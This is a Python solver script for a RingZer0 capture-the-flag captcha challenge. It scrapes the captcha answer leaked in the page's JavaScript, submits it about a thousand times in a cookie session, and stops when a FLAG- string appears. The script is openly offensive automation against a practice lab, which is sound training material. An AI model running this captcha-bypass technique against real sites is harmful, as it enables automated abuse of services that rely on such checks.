#!/usr/bin/env python3
import os
import re
import sys
import time
from http.cookiejar import CookieJar
from pathlib import Path
from urllib.parse import urlencode, urljoin
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = "http://challenges.ringzer0ctf.com:10138/"
FORM = urljoin(BASE, "form1.php")
SUBMIT = urljoin(BASE, "captcha1.php")
OUT = Path(__file__).resolve().parent
TOKEN_RE = re.compile(r'if \(A == "([^"]+)"\)')
IMG_RE = re.compile(r'<img[^>]+src="([^"]+)"', re.I)
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}./+=:-]+")
COUNT_RE = re.compile(r"You now(?: have)?\s+(\d+)", re.I)


def open_req(opener, url, data=None, referer=None):
    headers = {"User-Agent": "captcha-i-1000-solver/1.0", "Accept": "*/*"}
    if referer:
        headers["Referer"] = referer
    body = None
    if data is not None:
        body = urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    resp = opener.open(Request(url, data=body, headers=headers), timeout=15)
    raw = resp.read()
    return resp.status, resp.geturl(), dict(resp.headers), raw


def one_round(opener):
    _, _, _, raw = open_req(opener, FORM)
    form = raw.decode("utf-8", "replace")
    token_m = TOKEN_RE.search(form)
    img_m = IMG_RE.search(form)
    if not token_m or not img_m:
        raise RuntimeError("missing token or image in form")
    token = token_m.group(1)
    img_url = urljoin(FORM, img_m.group(1))
    open_req(opener, img_url, referer=FORM)
    _, _, _, post_raw = open_req(opener, SUBMIT, data={"captcha": token}, referer=FORM)
    text = post_raw.decode("utf-8", "replace")
    return token, text


def main():
    nonce = os.environ.get("VERIFY_NONCE") or (sys.argv[1] if len(sys.argv) > 1 else "NO_NONCE")
    print(f"NONCE={nonce}")
    jar = CookieJar()
    opener = build_opener(HTTPCookieProcessor(jar))
    last_text = ""
    target = int(os.environ.get("CAPTCHA_TARGET", "1000"))
    delay = float(os.environ.get("CAPTCHA_DELAY", "0.015"))
    for i in range(1, target + 25):
        token, text = one_round(opener)
        last_text = text
        flags = sorted(set(FLAG_RE.findall(text)))
        count_m = COUNT_RE.search(text)
        count = int(count_m.group(1)) if count_m else None
        if i == 1 or i % 50 == 0 or flags or (count is not None and count >= target):
            print(f"round={i} token={token} count={count} flags={flags}")
        if flags:
            (OUT / "solve_1000_last.html").write_text(text)
            print(flags[0])
            print(f"NONCE={nonce}")
            return 0
        if count is not None and count >= target and "FLAG-" not in text:
            print("target count reached without visible FLAG-*; continuing a few extra rounds")
        if delay:
            time.sleep(delay)
    (OUT / "solve_1000_last.html").write_text(last_text)
    print("no FLAG-* found")
    print(last_text[-1000:])
    return 1


if __name__ == "__main__":
    sys.exit(main())
